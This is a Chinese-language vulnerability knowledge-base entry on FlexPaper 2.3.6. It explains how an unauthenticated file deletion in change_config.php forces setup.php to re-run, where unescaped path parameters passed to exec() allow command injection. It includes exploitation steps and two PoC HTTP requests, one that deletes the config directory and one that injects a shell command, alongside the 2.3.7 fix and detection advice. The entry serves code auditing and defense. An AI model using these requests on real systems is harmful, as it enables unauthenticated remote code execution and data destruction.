---
id: web-php-flexpaper-change-config-delete-reinstall-setup-exec-rce
title: FlexPaper 2.3.6 未授权任意文件删除清空配置触发重装：setup.php 的 PDF2SWF_PATH/PDF2JSON_PATH GET 参数直入 exec 造成命令注入 RCE
type: scenario
domain: web
path: web/php/rce
technique: flexpaper-change-config-unlink-reinstall-setup-exec-rce
tags:
- web
- php
- flexpaper
- arbitrary-file-delete
- unlink
- installer
- reinstall
- command-injection
- exec
- rce
- code-audit
cve: []
severity: critical
confidence: medium
affected_versions: 2.3.6（2.3.7 安全更新修复）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1242
  verified_at: '2026-12-14T10:47:09+08:00'
  notes: 已对照原文与28张截图核对：2.3.6/2.3.7 diff 的 5 个安全文件、change_config.php 第54行 auth、SAVE_CONFIG→SWF_Directory→path.swf→glob unlink 链、setup.php admin.password 检查与 PDF2SWF_PATH/PDF2JSON_PATH 直入 exec、config.ini 安装前后状态等与原文一致；已将 pdf2jsonEnabled 的参数按截图修正为 -help；PoC 为按代码拼接构造未复跑；affected_versions 按原文 2.3.6 受影响、2.3.7 修复设置
url: /docs/web/php/rce/web-php-flexpaper-change-config-delete-reinstall-setup-exec-rce/
draft: false
kb_aliases:
- FlexPaper RCE
- FlexPaper 重装漏洞
- change_config.php 任意文件删除
- SWF_Directory unlink
- setup.php 命令注入
- PDF2SWF_PATH exec
- FlexPaper 2.3.6
---

## 一句话结论

FlexPaper 2.3.6 的 `change_config.php` 把管理员身份校验放在第 54 行，前面的 `SAVE_CONFIG` 处理未授权可达：POST 的 `SWF_Directory` 被直接赋给 `path.swf`，随后 unlink 循环按该路径删除文件。未授权攻击者借此删除 `php/config` 下的配置文件（`admin.password` 置空），使 `setup.php` 的“已安装”检查失效、重新进入安装流程；`setup.php` 又把 GET 的 `PDF2SWF_PATH`/`PDF2JSON_PATH` 直接拼进 `exec('"'.$path.'" --version 2>&1')`，闭合双引号即可注入命令，最终形成未授权 RCE。

## 原理

- **版本 diff**：2.3.7 相对 2.3.6 修改 7 个 php 文件，其中 `change_config.php`、`index.php`、`setup.php`、`simple_document.php`、`split_document.php` 为安全相关（`mudraw_php5.php`、`view.php` 与本次修复无关）。
- **未授权代码段**：2.3.6 的 `change_config.php` 中，管理员校验 `if(!isset($_SESSION['FLEXPAPER_AUTH'])) { header('Location: index.php'); exit; }` 位于第 54 行，第 1–53 行先执行。第 13–17 行 `if(isset($_POST['SAVE_CONFIG'])) { ... $path_pdf_workingdir = $_POST['SWF_Directory']; }`；第 38 行 `$configs['path.swf'] = $path_pdf_workingdir;`；第 44 行保存配置；第 45–48 行 `$dir = $configManager->getConfig('path.swf'); foreach(glob($dir.'.*.*') as $v) { unlink($v); }`——`$dir` 完全由攻击者控制，原文用它清空指定目录（指向配置文件的路径前缀即可命中 `config.ini.php` 等）。
- **2.3.7 修复**：把 auth 校验移到文件开头（7–11 行），新增 `setup.php` 存在性检查，并把 unlink 限定为 `*.swf`/`*.png`/`*.jpg`。
- **setup.php 命令注入**：`pdf2swfEnabled($path_to_pdf2swf)` 内为 `exec('"'.$path_to_pdf2swf.'" --version 2>&1', $out)`；`pdf2jsonEnabled` 同理执行 `-help 2>&1`。`$path_to_pdf2swf = $_GET['PDF2SWF_PATH']`（57–60 行）、`$path_to_pdf2json = $_GET['PDF2JSON_PATH']`（70–75 行）并写入 session，随后在 111 行、328–330 行被调用。参数未做任何 shell 转义，双引号闭合后即可用 `&`/`|` 追加命令。
- **已安装检查**：`setup.php` 用 `if($configManager->getConfig('admin.password')!=null) { header('Location: index.php'); exit; }` 判断是否已安装；`admin.password` 来自 `php/config/config.ini.win.php`，安装前不存在，安装后写入 `admin.username`/`admin.password`/`licensekey`。
- **链为什么闭合**：删除 config 文件 → `admin.password` 为 null → `setup.php` 不再 exit、进入安装流程 → 探测转换工具时执行攻击者可控路径 → 命令注入。`index.php` 只提示“安装完成后删除 setup.php”但没有强制，setup.php 常被留在生产环境。
- **无需登录**：删除请求在 auth 检查之前处理；`setup.php` 本身也没有访问限制，只要文件存在即可访问。

## 触发条件

- FlexPaper 2.3.6（或未包含 2.3.7 修复的版本），`php/change_config.php` 与 `php/setup.php` 可从外部访问。
- 安装后 `setup.php` 未删除（常见），且 PHP 未禁用 `exec`。
- Web 进程对 `php/config` 目录有删除权限。
- Windows/Linux 均可，注入语法按 exec 拼接方式调整（Windows 分支路径被双引号包裹）。

## 利用步骤

1. 指纹识别 FlexPaper（`php/simple_document.php`、`php/view.php` 等），确认 `change_config.php` 可直接访问且未跳转登录。
2. 向 `change_config.php` POST `SAVE_CONFIG=1&PDF_Directory=...&SWF_Directory=<配置路径前缀>`；未授权分支执行到 unlink，删除 `config.ini.php`/`config.ini.win.php` 等配置文件。
3. 访问 `setup.php`；`admin.password` 已为空，不再 exit，进入安装/环境检查流程。
4. 在 `setup.php` 请求中带 `PDF2SWF_PATH`（或 `PDF2JSON_PATH`）参数，闭合 exec 的双引号并追加命令（如 `...pdf2swf.exe" & whoami & rem "`），使 `--version 2>&1` 前的命令被注入执行。
5. 通过写文件/外带确认执行结果；必要时完成安装向导或直接利用命令执行进一步控制。

## PoC

```http
# 1) 未授权删除配置文件（SWF_Directory 控制 unlink 的 $dir；按目标路径调整）
POST /flexpaper/php/change_config.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: ...

SAVE_CONFIG=1&PDF_Directory=C%3A%5Cinetpub%5Cwwwroot%5Cflexpaper%5Cpdf&SWF_Directory=C%3A%5Cinetpub%5Cwwwroot%5Cflexpaper%5Cphp%5Cconfig
```

```http
# 2) 重装流程中命令注入（引号闭合 + & 追加 + rem 注释掉程序追加的后缀）
GET /flexpaper/php/setup.php?PDF2SWF_PATH=C%3A%5Cswftools%5Cpdf2swf.exe%22%20%26%20whoami%20%3E%20C%3A%5Cinetpub%5Cwwwroot%5Cout.txt%20%26%20rem%20%22 HTTP/1.1
Host: target
```

说明：原文只给出两个漏洞点与参数名，未给出完整 PoC 与注入串；上述请求按代码拼接方式构造，`SWF_Directory` 的取值需按目标文件命名（原文描述为清空 config 目录）调整，未复跑。

## 变体与关联

- 变体：若 `setup.php` 已被删除，任意文件删除仍可清空上传目录/缓存造成破坏，或删除其它可触发重装的锁文件；若 exec 被禁用，可尝试删除 `.htaccess`/配置文件造成其它影响。
- 关联：同组件 IP-guard WebServer 内置 FlexPaper 的 `view.php` doc/page 参数命令注入见 [[web-php-rce-ipguard-flexpaper-view-php-command-injection]]（不同入口，同为转换命令拼接）；安装程序已安装判断缺 exit 的重装接管见 [[web-php-missing-exit-installer-lock-reinstall]]；任意文件删除类见 [[web-php-wuzhicms-attachment-del-url-arbitrary-file-delete]]。
- 边界：2.3.7 修复后（auth 前移 + setup.php 检查 + 限定后缀）链失效；`setup.php` 被删除或 exec 被禁用时 RCE 不成立。

## 检测与防御

- 组件侧：升级到 2.3.7+；安装后删除 `setup.php`；`change_config.php` 的 auth 校验放到文件最前；unlink 目标做白名单与 `realpath` 校验。
- 代码审计：搜索安装/配置脚本中位于 auth 检查之前的危险操作（unlink/exec/file_put_contents），以及 setup/install 页面中直接取自 GET/POST 的 exec 参数。
- 运行期：监控对 `config.ini.php` 的删除、安装向导被重复访问、转换工具路径参数含引号/管道符；限制 Web 进程对配置目录的删除权限。
